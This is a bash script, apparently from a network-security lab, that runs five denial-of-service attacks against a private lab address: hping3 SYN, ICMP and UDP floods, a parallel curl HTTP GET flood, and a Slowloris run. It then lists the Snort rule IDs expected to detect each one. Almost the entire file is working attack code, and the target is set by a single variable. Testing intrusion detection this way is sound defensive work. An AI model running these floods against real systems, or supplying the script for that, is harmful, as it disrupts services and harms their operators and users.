#!/bin/bash

# ============================================
# DoS Attack Simulation Script
# Using hping3 and custom scripts
# ============================================

WEB_SERVER="172.20.0.20"
WEB_PORT="80"

echo "╔══════════════════════════════════════════════════════════════╗"
echo "║              DoS ATTACK SIMULATION                           ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""
echo "[!] WARNING: These attacks are for educational purposes only!"
echo "[!] Running against: $WEB_SERVER:$WEB_PORT"
echo ""

# 1. TCP SYN Flood (Limited)
echo "[1/5] TCP SYN Flood (10 seconds)..."
echo "Command: hping3 -S --flood -p $WEB_PORT $WEB_SERVER"
timeout 10 hping3 -S --flood -p $WEB_PORT $WEB_SERVER 2>/dev/null &
HPING_PID=$!
sleep 12
kill $HPING_PID 2>/dev/null
echo "[+] SYN Flood complete"
echo ""
sleep 2

# 2. ICMP Flood (Ping Flood)
echo "[2/5] ICMP Flood (10 seconds)..."
echo "Command: hping3 --icmp --flood $WEB_SERVER"
timeout 10 hping3 --icmp --flood $WEB_SERVER 2>/dev/null &
HPING_PID=$!
sleep 12
kill $HPING_PID 2>/dev/null
echo "[+] ICMP Flood complete"
echo ""
sleep 2

# 3. UDP Flood
echo "[3/5] UDP Flood (10 seconds)..."
echo "Command: hping3 --udp --flood -p 53 $WEB_SERVER"
timeout 10 hping3 --udp --flood -p 53 $WEB_SERVER 2>/dev/null &
HPING_PID=$!
sleep 12
kill $HPING_PID 2>/dev/null
echo "[+] UDP Flood complete"
echo ""
sleep 2

# 4. HTTP GET Flood
echo "[4/5] HTTP GET Flood (50 requests)..."
for i in {1..50}; do
    curl -s -o /dev/null "http://$WEB_SERVER/" &
done
wait
echo "[+] HTTP GET Flood complete"
echo ""
sleep 2

# 5. Slowloris Attack (Python)
echo "[5/5] Slowloris Attack (30 seconds)..."
echo "Command: python3 slowloris.py $WEB_SERVER $WEB_PORT 30"
python3 /opt/scripts/slowloris.py $WEB_SERVER $WEB_PORT 30
echo "[+] Slowloris Attack complete"
echo ""

echo "╔══════════════════════════════════════════════════════════════╗"
echo "║              DoS ATTACKS COMPLETE                            ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""
echo "[*] Snort should have detected the following attacks:"
echo "    - TCP SYN Flood (SID: 1000010)"
echo "    - ICMP Flood (SID: 1000014)"
echo "    - UDP Flood (SID: 1000013)"
echo "    - HTTP Flood (SID: 1000011)"
echo "    - Slowloris Attack (SID: 1000012)"
echo ""
